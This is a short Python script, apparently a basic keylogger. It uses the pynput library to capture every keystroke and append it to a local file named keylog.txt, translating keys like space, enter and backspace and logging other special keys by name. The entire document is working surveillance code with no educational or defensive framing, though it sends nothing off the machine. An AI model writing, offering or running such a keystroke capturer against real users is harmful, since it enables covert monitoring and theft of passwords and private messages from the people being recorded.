from pynput import keyboard

IGNORAR = {

    keyboard.Key.shift,
    keyboard.Key.ctrl,
    keyboard.Key.alt,
    keyboard.Key.cmd,
    keyboard.Key.caps_lock,
    keyboard.Key.tab,
    keyboard.Key.esc,
}


def on_press(key):
    try:  
        with open("keylog.txt", "a", encoding="utf-8") as f:
            f.write(key.char)

    except Exception:
        with open("keylog.txt", "a", encoding="utf-8") as f:   
            
            if key == keyboard.Key.space:
                f.write(" ")
            elif key ==keyboard.Key.enter:
                f.write("\n")
            elif key ==keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write("[BACKSPACE]")
            elif key == keyboard.Key.delete:
                f.write("[DELETE]")
            elif key == keyboard.Key.shift:
                f.write("[SHIFT]")
            elif key in IGNORAR:
                pass
            else:
                f.write(f"[{key}]")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()